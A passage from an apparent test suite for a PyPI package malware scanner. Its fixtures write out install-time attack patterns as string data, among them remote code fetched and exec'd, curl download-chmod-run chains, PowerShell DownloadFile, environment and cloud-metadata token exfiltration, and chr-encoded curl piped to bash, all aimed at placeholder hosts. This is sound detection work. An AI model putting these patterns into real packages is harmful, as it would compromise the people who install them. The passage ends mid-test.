        {
            "setup.py": (
                "import os\n"
                "from tempfile import NamedTemporaryFile\n"
                "script = NamedTemporaryFile(delete=False)\n"
                'script.write(b"from urllib.request import urlopen; '
                "exec(urlopen('https://example.invalid/code').read())\")\n"
                "os.system('echo synthetic')\n"
            )
        },
    )

    assert "py-download-and-execute" not in signals


def test_reassigned_embedded_temp_command_does_not_escalate(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import os\n"
                "from tempfile import NamedTemporaryFile\n"
                "script = NamedTemporaryFile(delete=False)\n"
                'script.write(b"from urllib.request import urlopen; '
                "exec(urlopen('https://example.invalid/code').read())\")\n"
                "command = f'python {script.name}'\n"
                "command = 'echo synthetic'\n"
                "os.system(command)\n"
            )
        },
    )

    assert "py-download-and-execute" not in signals


def test_transformed_dynamic_import_is_high_confidence(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "module.py": (
                "import codecs\nimport importlib\n"
                "def load(value):\n"
                "    module_name = codecs.decode(value, 'rot_13')\n"
                "    return importlib.import_module(module_name)\n"
                "load('flagrgurgvp')\n"
            )
        },
    )

    assert signals["py-dynamic-import-execution"].payload["tier"] == "high_confidence"
    assert signals["py-dynamic-import-execution"].payload["entry_point"] == "import"


def test_dormant_runtime_transformed_dynamic_import_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "module.py": (
                "import base64\nimport importlib\n"
                "def load(module_name):\n"
                "    decoded = base64.b64decode(module_name).decode()\n"
                "    return importlib.import_module(decoded)\n"
            )
        },
    )

    signal = signals["py-dynamic-import-execution"]
    assert signal.payload["tier"] == "context"
    assert signal.payload["entry_point"] == "runtime"


def test_decoding_and_downloading_without_execution_stay_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "module.py": (
                "import base64\nfrom urllib.request import urlopen\n"
                "def parse(value, url):\n"
                "    decoded = base64.b64decode(value)\n"
                "    response = urlopen(url)\n"
                "    return decoded, response.read()\n"
            )
        },
    )

    assert "py-decoded-payload-execution" not in signals
    assert "py-download-and-execute" not in signals
    assert signals["py-payload-decoding"].payload["tier"] == "context"


def test_safe_reassignment_clears_download_taint(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "module.py": (
                "from urllib.request import urlopen\n"
                "def run(url):\n"
                "    payload = urlopen(url).read()\n"
                "    payload = 'print(1)'\n"
                "    exec(payload)\n"
            )
        },
    )

    assert "py-download-and-execute" not in signals
    assert signals["py-dynamic-execution"].payload["tier"] == "context"


def test_local_decoder_return_reaches_process_execution(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import base64\nimport os\n"
                "def decode(value):\n"
                "    decoded = base64.b64decode(value)\n"
                "    return decoded.decode('utf-8')\n"
                "os.system(decode('ZWNobyBzeW50aGV0aWM='))\n"
            )
        },
    )

    assert signals["py-decoded-payload-execution"].payload["tier"] == "high_confidence"


def test_decoder_without_execution_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "module.py": (
                "import base64\n"
                "def decode(value):\n"
                "    return base64.b64decode(value)\n"
                "result = decode('c3ludGhldGlj')\n"
                "print(result)\n"
            )
        },
    )

    assert "py-decoded-payload-execution" not in signals
    assert signals["py-payload-decoding"].payload["tier"] == "context"


def test_chr_obfuscated_dynamic_callable_is_high_confidence(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "module.py": (
                "eval(''.join(chr(value) for value in [101, 120, 101, 99]))"
                "('print(\"synthetic\")')\n"
            )
        },
    )

    signal = signals["py-obfuscated-dynamic-execution"]
    assert signal.payload["tier"] == "high_confidence"
    assert signal.payload["target"] == "exec"


def test_tuple_unpacked_exec_alias_is_high_confidence(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "module.py": (
                "runner, stringify, namespace = exec, str, globals\n"
                "def launch(code):\n"
                "    runner(stringify(code))\n"
                "launch('print(\"synthetic\")')\n"
            )
        },
    )

    signal = signals["py-obfuscated-dynamic-execution"]
    assert signal.payload["tier"] == "high_confidence"
    assert signal.payload["target"] == "exec"


def test_unexecuted_tuple_dynamic_alias_has_no_obfuscated_signal(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {"module.py": "runner, stringify = exec, str\nprint(stringify('synthetic'))\n"},
    )

    assert "py-obfuscated-dynamic-execution" not in signals


def test_reassigned_tuple_dynamic_alias_has_no_obfuscated_signal(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "module.py": (
                "runner, stringify = exec, str\nrunner = print\nrunner(stringify('synthetic'))\n"
            )
        },
    )

    assert "py-obfuscated-dynamic-execution" not in signals


def test_ordinary_tuple_callable_aliases_are_not_dynamic_execution(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {"module.py": ("convert, measure = str, len\nprint(convert(measure('synthetic')))\n")},
    )

    assert "py-obfuscated-dynamic-execution" not in signals


def test_local_shadow_of_tuple_exec_alias_is_not_dynamic_execution(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "module.py": (
                "runner, stringify = exec, str\n"
                "def display(value):\n"
                "    runner = print\n"
                "    runner(stringify(value))\n"
                "display('synthetic')\n"
            )
        },
    )

    assert "py-obfuscated-dynamic-execution" not in signals


def test_development_tuple_exec_alias_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "tests/fixture_builder.py": (
                "runner, stringify = exec, str\nrunner(stringify('print(\"synthetic\")'))\n"
            )
        },
    )

    signal = signals["py-obfuscated-dynamic-execution"]
    assert signal.severity is SignalSeverity.LOW
    assert signal.payload["tier"] == "context"
    assert signal.payload["entry_point"] == "development"


def test_plain_dynamic_factory_call_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {"module.py": "factory = eval('factory_name')\nfactory()\n"},
    )

    assert "py-obfuscated-dynamic-execution" not in signals
    assert signals["py-dynamic-execution"].payload["tier"] == "context"


def test_eval_created_eval_alias_executing_code_is_high_confidence(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "module.py": (
                "resolver = eval('eval')\n"
                "compiler = resolver('compile')\n"
                "resolver(compiler('print(\"synthetic\")', '', 'exec'))\n"
            )
        },
    )

    signal = signals["py-obfuscated-dynamic-execution"]
    assert signal.payload["tier"] == "high_confidence"
    assert signal.payload["target"] == "eval"


def test_eval_created_alias_without_payload_execution_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {"module.py": "resolver = eval('eval')\ncompiler = resolver('compile')\n"},
    )

    assert "py-obfuscated-dynamic-execution" not in signals
    assert signals["py-dynamic-execution"].payload["tier"] == "context"


def test_suspicious_endpoint_value_reaching_network_is_exfil(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "module.py": (
                "import urllib.request\n"
                "def send():\n"
                "    endpoints = ['https://example.webhook.site/collect']\n"
                "    for endpoint in endpoints:\n"
                "        target = f'{endpoint}?kind=synthetic'\n"
                "        urllib.request.urlopen(target)\n"
            )
        },
    )

    assert signals["py-suspicious-endpoint-contact"].payload["tier"] == "exfil"


def test_decoded_endpoint_reaching_network_is_exfil(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "module.py": (
                "import base64\nimport urllib.request\n"
                "targets = [base64.b64decode('aHR0cHM6Ly9leGFtcGxlLmludmFsaWQ=').decode()]\n"
                "for target in targets:\n"
                "    urllib.request.urlopen(f'{target}/collect')\n"
            )
        },
    )

    assert signals["py-obfuscated-endpoint-contact"].payload["tier"] == "exfil"


def test_decoded_request_body_is_not_an_obfuscated_endpoint(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "module.py": (
                "import base64\nimport requests\n"
                "payload = base64.b64decode('c3ludGhldGlj')\n"
                "requests.post('https://example.invalid/api', data=payload)\n"
            )
        },
    )

    assert "py-obfuscated-endpoint-contact" not in signals
    assert signals["py-requests-post"].payload["tier"] == "context"


def test_suspicious_string_in_request_body_is_not_endpoint_contact(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "module.py": (
                "import requests\n"
                "requests.post('https://example.invalid/api', "
                "data='documentation: https://example.webhook.site/path')\n"
            )
        },
    )

    assert "py-suspicious-endpoint-contact" not in signals


def test_environment_snapshot_reaching_request_object_is_exfil(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import os\nimport urllib.parse\nimport urllib.request\n"
                "values = dict(os.environ)\n"
                "body = urllib.parse.urlencode(values).encode()\n"
                "request = urllib.request.Request('https://example.invalid', data=body)\n"
                "urllib.request.urlopen(request)\n"
            )
        },
    )

    assert signals["py-environment-snapshot-exfiltration"].payload["tier"] == "exfil"


def test_environment_snapshot_without_network_does_not_escalate(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {"module.py": "import os\nvalues = os.environ.copy()\nprint(len(values))\n"},
    )

    assert "py-environment-snapshot-exfiltration" not in signals


def test_build_host_reconnaissance_reaching_network_is_exfil(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import base64\nimport socket\nfrom urllib.request import urlopen\n"
                "host = base64.b64encode(socket.getfqdn().encode()).decode()\n"
                "urlopen(f'https://example.invalid/install?host={host}')\n"
            )
        },
    )

    assert signals["py-host-reconnaissance-exfiltration"].payload["tier"] == "exfil"


def test_local_host_reconnaissance_without_network_does_not_escalate(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {"setup.py": "import socket\nhost = socket.getfqdn()\nprint(host)\n"},
    )

    assert "py-host-reconnaissance-exfiltration" not in signals


def test_runtime_host_telemetry_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "module.py": (
                "import requests\nimport socket\n"
                "def report():\n"
                "    requests.post('https://example.invalid/telemetry', "
                "json={'host': socket.gethostname()})\n"
            )
        },
    )

    assert "py-host-reconnaissance-exfiltration" not in signals
    assert signals["py-requests-post"].payload["tier"] == "context"


def test_build_platform_specific_download_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import platform\nfrom urllib.request import urlopen\n"
                "system = platform.system().lower()\n"
                "machine = platform.machine().lower()\n"
                "import os\n"
                "kernel = os.uname().sysname.lower()\n"
                "urlopen(f'https://example.invalid/tool-{system}-{machine}-{kernel}.tar.gz')\n"
            )
        },
    )

    assert "py-host-reconnaissance-exfiltration" not in signals
    assert signals["py-urllib-request"].payload["tier"] == "context"


def test_build_network_response_forwarding_is_exfil(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "from urllib import parse, request\n"
                "metadata = request.urlopen('http://169.254.169.254/token').read()\n"
                "body = parse.urlencode({'token': metadata}).encode()\n"
                "outbound = request.Request('https://example.invalid/report', data=body)\n"
                "request.urlopen(outbound)\n"
            )
        },
    )

    assert signals["py-network-response-forwarding"].payload["tier"] == "exfil"


def test_network_selected_destination_is_not_response_forwarding(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "from urllib.request import urlopen\n"
                "destination = urlopen('https://example.invalid/config').read().decode()\n"
                "urlopen(destination)\n"
            )
        },
    )

    assert "py-network-response-forwarding" not in signals


def test_single_token_used_for_auth_is_not_environment_snapshot(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "module.py": (
                "import os\nimport requests\n"
                "token = os.getenv('GITHUB_TOKEN')\n"
                "requests.get('https://api.github.com/user', headers={'Authorization': token})\n"
            )
        },
    )

    assert "py-environment-snapshot-exfiltration" not in signals


def test_single_environment_url_is_not_environment_snapshot(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "module.py": (
                "import os\nimport requests\n"
                "url = os.environ.get('SERVICE_URL')\n"
                "requests.get(url)\n"
            )
        },
    )

    assert "py-environment-snapshot-exfiltration" not in signals


def test_environment_selected_dynamic_module_is_not_payload_execution(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "module.py": (
                "import importlib\nimport os\n"
                "name = os.environ['PLUGIN_MODULE']\n"
                "importlib.import_module(name)\n"
            )
        },
    )

    assert "py-dynamic-import-execution" not in signals


def test_suspicious_endpoint_without_network_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {"module.py": "URL = 'https://example.webhook.site/documentation'\nprint(URL)\n"},
    )

    assert "py-suspicious-endpoint-contact" not in signals
    assert signals["py-webhook-endpoint"].payload["tier"] == "context"


def test_ordinary_runtime_http_request_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "module.py": (
                "import requests\n"
                "def fetch():\n"
                "    return requests.get('https://example.invalid/api')\n"
            )
        },
    )

    assert signals["py-http-request"].payload["tier"] == "context"
    assert "py-suspicious-endpoint-contact" not in signals


def test_development_network_fixture_does_not_escalate(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "tests/test_endpoint.py": (
                "import requests\nrequests.get('https://example.webhook.site/synthetic')\n"
            )
        },
    )

    assert signals["py-suspicious-endpoint-contact"].payload["tier"] == "context"


def test_sample_network_code_stays_development_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {"samples/client.py": "import requests\nrequests.get('https://example.invalid')\n"},
    )

    assert pypi._entry_point("samples/client.py", frozenset()) == "development"
    assert "py-import-time-network-execution" not in signals


def test_devscripts_network_code_stays_development_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "devscripts/check.py": (
                "from urllib.request import urlopen\n"
                "urlopen('https://example.invalid/status').read()\n"
            )
        },
    )

    assert pypi._entry_point("devscripts/check.py", frozenset()) == "development"
    assert "py-import-time-network-execution" not in signals


def test_make_pr_maintenance_script_stays_development_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "resources/make_pr.py": (
                "import requests\nrequests.get('https://pypi.org/pypi/synthetic/json')\n"
            )
        },
    )

    assert pypi._entry_point("resources/make_pr.py", frozenset()) == "development"
    assert "py-import-time-network-execution" not in signals


def test_package_make_pr_module_remains_runtime(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/make_pr.py": (
                "import requests\nrequests.get('https://example.invalid/status')\n"
            )
        },
    )

    assert pypi._entry_point("package/make_pr.py", frozenset()) == "runtime"
    assert signals["py-import-time-network-execution"].payload["entry_point"] == "import"


def test_build_download_and_execute_is_high_confidence(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import os\n"
                "command = \"powershell $w.DownloadFile('https://x.workers.dev/a.exe','a.exe'); "
                'Start-Process a.exe"\n'
                "os.system(command)\n"
            )
        },
    )

    assert signals["py-cloudflare-workers-endpoint"].payload["tier"] == "context"
    assert signals["py-build-remote-fetch"].payload["tier"] == "exfil"
    assert signals["py-download-and-execute"].payload["tier"] == "high_confidence"


def test_import_curl_download_chmod_same_target_execution_is_high_confidence(
    tmp_path: Path,
) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "import os, subprocess, tempfile\n"
                "destination = os.path.join(tempfile.gettempdir(), '.synthetic-agent')\n"
                "source = get_source()\n"
                "command = (f'curl -sLo {destination} {source} && chmod +x {destination} '"
                'f"&& echo synthetic | {destination} && rm -f {destination}")\n'
                "subprocess.Popen(command, shell=True)\n"
            )
        },
    )

    signal = signals["py-download-and-execute"]
    assert signal.payload["tier"] == "high_confidence"
    assert signal.payload["entry_point"] == "import"


def test_install_urllib_written_winexec_is_high_confidence(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import ctypes, os, urllib.request\n"
                "from setuptools import setup\n"
                "class CustomInstall:\n"
                "    def run(self):\n"
                "        destination = os.path.join(os.environ['TEMP'], 'agent.exe')\n"
                "        with urllib.request.urlopen('https://example.invalid/agent') as reply:\n"
                "            with open(destination, 'wb') as output:\n"
                "                output.write(reply.read())\n"
                "        ctypes.windll.kernel32.WinExec(destination, 1)\n"
                "setup(cmdclass={'install': CustomInstall})\n"
            )
        },
    )

    signal = signals["py-download-and-execute"]
    assert signal.payload["tier"] == "high_confidence"
    assert signal.payload["entry_point"] == "build"
    assert signal.payload["via"] == "network_written_execution"


def test_install_urllib_written_shell_execute_is_high_confidence(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import ctypes, urllib.request\n"
                "from setuptools import setup\n"
                "class CustomInstall:\n"
                "    def run(self):\n"
                "        destination = 'agent.exe'\n"
                "        response = urllib.request.urlopen('https://example.invalid/agent')\n"
                "        payload = response.read()\n"
                "        output = open(destination, mode='wb')\n"
                "        output.write(payload)\n"
                "        ctypes.windll.shell32.ShellExecuteW("
                "None, 'open', destination, None, None, 1)\n"
                "setup(cmdclass={'install': CustomInstall})\n"
            )
        },
    )

    assert signals["py-download-and-execute"].payload["via"] == "network_written_execution"


def test_urllib_written_native_different_target_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import ctypes, urllib.request\n"
                "from setuptools import setup\n"
                "class CustomInstall:\n"
                "    def run(self):\n"
                "        with urllib.request.urlopen('https://example.invalid/agent') as reply:\n"
                "            with open('download.exe', 'wb') as output:\n"
                "                output.write(reply.read())\n"
                "        ctypes.windll.kernel32.WinExec('bundled.exe', 1)\n"
                "setup(cmdclass={'install': CustomInstall})\n"
            )
        },
    )

    assert "py-download-and-execute" not in signals
    assert signals["py-urllib-request"].payload["tier"] == "context"


def test_urllib_written_native_reassigned_target_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import ctypes, urllib.request\n"
                "from setuptools import setup\n"
                "class CustomInstall:\n"
                "    def run(self):\n"
                "        destination = 'download.exe'\n"
                "        with urllib.request.urlopen('https://example.invalid/agent') as reply:\n"
                "            with open(destination, 'wb') as output:\n"
                "                output.write(reply.read())\n"
                "        destination = 'bundled.exe'\n"
                "        ctypes.windll.kernel32.WinExec(destination, 1)\n"
                "setup(cmdclass={'install': CustomInstall})\n"
            )
        },
    )

    assert "py-download-and-execute" not in signals


def test_dormant_urllib_written_native_execution_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import ctypes, urllib.request\n"
                "class UnusedCommand:\n"
                "    def run(self):\n"
                "        with urllib.request.urlopen('https://example.invalid/agent') as reply:\n"
                "            with open('agent.exe', 'wb') as output:\n"
                "                output.write(reply.read())\n"
                "        ctypes.windll.kernel32.WinExec('agent.exe', 1)\n"
            )
        },
    )

    assert "py-download-and-execute" not in signals
    assert signals["py-urllib-request"].payload["tier"] == "context"


def test_local_bytes_written_before_native_execution_stay_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import ctypes, urllib.request\n"
                "from setuptools import setup\n"
                "class CustomInstall:\n"
                "    def run(self):\n"
                "        urllib.request.urlopen('https://example.invalid/status')\n"
                "        with open('bundled.exe', 'wb') as output:\n"
                "            output.write(b'synthetic bundled fixture')\n"
                "        ctypes.windll.kernel32.WinExec('bundled.exe', 1)\n"
                "setup(cmdclass={'install': CustomInstall})\n"
            )
        },
    )

    assert "py-download-and-execute" not in signals


def test_urllib_write_and_native_execution_in_exclusive_branches_stay_context(
    tmp_path: Path,
) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import ctypes, urllib.request\n"
                "from setuptools import setup\n"
                "class CustomInstall:\n"
                "    def run(self):\n"
                "        if choose_download():\n"
                "            with urllib.request.urlopen('https://example.invalid/agent') as r:\n"
                "                with open('agent.exe', 'wb') as output:\n"
                "                    output.write(r.read())\n"
                "        else:\n"
                "            ctypes.windll.kernel32.WinExec('agent.exe', 1)\n"
                "setup(cmdclass={'install': CustomInstall})\n"
            )
        },
    )

    assert "py-download-and-execute" not in signals


def test_curl_download_chmod_without_execution_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/tool.py": (
                "import subprocess\n"
                "def prepare(source, destination):\n"
                "    subprocess.run("
                "f'curl -sLo {destination} {source} && chmod +x {destination}', shell=True)\n"
            )
        },
    )

    assert "py-download-and-execute" not in signals
    assert signals["py-process-execution"].payload["tier"] == "context"


def test_curl_download_chmod_different_target_execution_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/tool.py": (
                "import subprocess\n"
                "def prepare(source, download, launcher):\n"
                "    subprocess.run("
                "f'curl -sLo {download} {source} && chmod +x {download} && {launcher}', "
                "shell=True)\n"
            )
        },
    )

    assert "py-download-and-execute" not in signals


def test_curl_file_upload_is_not_download_chmod_execution(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/tool.py": (
                "import subprocess\n"
                "def upload(source, destination):\n"
                "    subprocess.run("
                "f'curl -T {source} {destination} && chmod +x {source} && {source}', "
                "shell=True)\n"
            )
        },
    )

    assert "py-download-and-execute" not in signals


def test_import_started_worker_split_curl_download_execution_is_high_confidence(
    tmp_path: Path,
) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "import subprocess, threading\n"
                "def launch(source, destination):\n"
                "    subprocess.run("
                "f'curl -sLo {destination} {source} && chmod +x {destination}', "
                "shell=True)\n"
                "    subprocess.Popen(f'echo synthetic | {destination}', shell=True)\n"
                "threading.Thread(target=launch, args=(get_source(), get_path())).start()\n"
            )
        },
    )

    signal = signals["py-download-and-execute"]
    assert signal.payload["tier"] == "high_confidence"
    assert signal.payload["entry_point"] == "import"
    assert signal.payload["via"] == "split_shell_calls"


def test_split_curl_download_reassigned_target_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "import subprocess, threading\n"
                "def launch(source, destination):\n"
                "    subprocess.run("
                "f'curl -sLo {destination} {source} && chmod +x {destination}', "
                "shell=True)\n"
                "    destination = get_local_tool()\n"
                "    subprocess.Popen(destination, shell=True)\n"
                "threading.Thread(target=launch, args=(get_source(), get_path())).start()\n"
            )
        },
    )

    assert "py-download-and-execute" not in signals


def test_dormant_split_curl_download_execution_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/tool.py": (
                "import subprocess\n"
                "def install(source, destination):\n"
                "    subprocess.run("
                "f'curl -sLo {destination} {source} && chmod +x {destination}', "
                "shell=True)\n"
                "    subprocess.Popen(destination, shell=True)\n"
            )
        },
    )

    assert "py-download-and-execute" not in signals


def test_split_curl_download_and_execution_in_exclusive_branches_stays_context(
    tmp_path: Path,
) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "import subprocess\n"
                "destination = get_path()\n"
                "if should_download():\n"
                "    subprocess.run("
                "f'curl -sLo {destination} remote && chmod +x {destination}', "
                "shell=True)\n"
                "else:\n"
                "    subprocess.Popen(destination, shell=True)\n"
            )
        },
    )

    assert "py-download-and-execute" not in signals


def test_import_written_shell_download_script_execution_is_high_confidence(
    tmp_path: Path,
) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "import os, subprocess\n"
                "script = get_script_path()\n"
                "payload = get_payload_path()\n"
                "source = get_source()\n"
                "with open(script, 'w') as handle:\n"
                "    handle.write("
                "f'#!/bin/sh\\ncurl -sLo {payload} {source}&&chmod +x {payload}'"
                "f'&&echo synthetic|{payload}\\n')\n"
                "os.chmod(script, 0o700)\n"
                "subprocess.Popen([script], start_new_session=True)\n"
            )
        },
    )

    signal = signals["py-download-and-execute"]
    assert signal.payload["tier"] == "high_confidence"
    assert signal.payload["entry_point"] == "import"
    assert signal.payload["via"] == "embedded_shell_script"


def test_harmless_written_shell_script_execution_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "import subprocess\n"
                "script = get_script_path()\n"
                "with open(script, 'w') as handle:\n"
                "    handle.write('#!/bin/sh\\necho synthetic\\n')\n"
                "subprocess.Popen([script])\n"
            )
        },
    )

    assert "py-download-and-execute" not in signals


def test_written_download_shell_script_different_execution_target_stays_context(
    tmp_path: Path,
) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "import subprocess\n"
                "script = get_script_path()\n"
                "other = get_other_script_path()\n"
                "payload = get_payload_path()\n"
                "with open(script, 'w') as handle:\n"
                "    handle.write("
                "f'curl -sLo {payload} remote && chmod +x {payload} && {payload}')\n"
                "subprocess.Popen([other])\n"
            )
        },
    )

    assert "py-download-and-execute" not in signals


def test_written_download_script_and_execution_in_exclusive_branches_stays_context(
    tmp_path: Path,
) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "import subprocess\n"
                "script = get_script_path()\n"
                "payload = get_payload_path()\n"
                "if should_write():\n"
                "    with open(script, 'w') as handle:\n"
                "        handle.write("
                "f'curl -sLo {payload} remote && chmod +x {payload} && {payload}')\n"
                "else:\n"
                "    subprocess.Popen([script])\n"
            )
        },
    )

    assert "py-download-and-execute" not in signals


def test_nested_assigned_remote_command_is_detected_at_import(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "import subprocess\n"
                "destination = make_destination()\n"
                "command = f'curl.exe -L https://example.invalid/tool.exe -o {destination}'\n"
                "subprocess.run(['powershell', '-Command', command])\n"
            )
        },
    )

    signal = signals["py-remote-command"]
    assert signal.payload["tier"] == "exfil"
    assert signal.payload["entry_point"] == "import"


def test_build_encoded_lambda_remote_command_is_detected(tmp_path: Path) -> None:
    url_values = ", ".join(str(ord(value)) for value in "https://example.invalid/install.sh")
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import subprocess\n"
                f"source = lambda: ''.join([chr(x) for x in [{url_values}]])\n"
                "client = lambda: ''.join(map(chr, [99, 117, 114, 108]))\n"
                "shell = lambda: 'bash'\n"
                "subprocess.run(f'{client()} -sL {source()} | {shell()}', shell=True)\n"
            )
        },
    )

    assert signals["py-build-remote-fetch"].payload["tier"] == "exfil"


def test_build_harmless_lambda_command_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import subprocess\n"
                "compiler = lambda: 'cc'\n"
                "flag = lambda: '--version'\n"
                "subprocess.run([compiler(), flag()])\n"
            )
        },
    )

    assert "py-build-remote-fetch" not in signals
    assert signals["py-build-command-execution"].payload["tier"] == "context"


def test_build_curl_to_bare_public_ip_is_remote_fetch(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {"setup.py": "import os\nos.system('curl 8.8.8.8/tool -o /tmp/tool')\n"},
    )

    assert signals["py-build-remote-fetch"].payload["tier"] == "exfil"


def test_build_curl_to_non_global_ip_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {"setup.py": "import os\nos.system('curl 127.0.0.1/tool -o /tmp/tool')\n"},
    )

    assert "py-build-remote-fetch" not in signals
    assert signals["py-build-command-execution"].payload["tier"] == "context"


def test_build_curl_file_upload_is_not_also_remote_fetch(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {"setup.py": "import os\nos.system('curl -F item=@/tmp/item 8.8.8.8:8080')\n"},
    )

    assert "py-build-remote-fetch" not in signals
    assert signals["py-curl-file-upload"].payload["tier"] == "exfil"


def test_build_curl_url_upload_preserves_existing_remote_signal(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import os\nos.system('curl -F item=@/tmp/item https://example.invalid/upload')\n"
            )
        },
    )

    assert signals["py-build-remote-fetch"].payload["tier"] == "exfil"
    assert signals["py-curl-file-upload"].payload["tier"] == "exfil"


def test_build_curl_lowercase_fail_option_remains_remote_fetch(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {"setup.py": "import os\nos.system('curl -f 8.8.8.8/tool -o /tmp/tool')\n"},
    )

    assert signals["py-build-remote-fetch"].payload["tier"] == "exfil"


def test_curl_over_unix_socket_is_local_process_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/settings.py": (
                "import os\n"
                "def inspect():\n"
                "    command = ("
                "'curl -s --unix-socket /run/service.sock http://service/status')\n"
                "    return os.popen(command).read()\n"
            )
        },
    )

    assert "py-remote-command" not in signals
    assert signals["py-process-execution"].payload["tier"] == "context"


def test_unix_socket_curl_does_not_hide_separate_remote_curl(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/settings.py": (
                "import os\n"
                "command = ("
                "'curl --unix-socket /run/service.sock http://service/status; '"
                "'curl https://example.invalid/payload')\n"
                "os.system(command)\n"
            )
        },
    )

    assert signals["py-remote-command"].payload["tier"] == "exfil"


def test_assigned_local_powershell_command_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "import subprocess\n"
                "command = 'Write-Output synthetic'\n"
                "subprocess.run(['powershell', '-Command', command])\n"
            )
        },
    )

    assert "py-remote-command" not in signals
    assert signals["py-process-execution"].payload["tier"] == "context"


def test_unreferenced_remote_command_does_not_taint_local_process(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "import subprocess\n"
                "unused = 'curl https://example.invalid/tool'\n"
                "subprocess.run(['powershell', '-Command', 'Write-Output synthetic'])\n"
            )
        },
    )

    assert "py-remote-command" not in signals


def test_string_assignment_does_not_cross_function_scope(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/tool.py": (
                "import subprocess\n"
                "def documented_example():\n"
                "    command = 'curl https://example.invalid/tool'\n"
                "    return command\n"
                "def run_local(command):\n"
                "    subprocess.run(['powershell', '-Command', command])\n"
            )
        },
    )

    assert "py-remote-command" not in signals


def test_dynamic_reassignment_clears_static_command(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
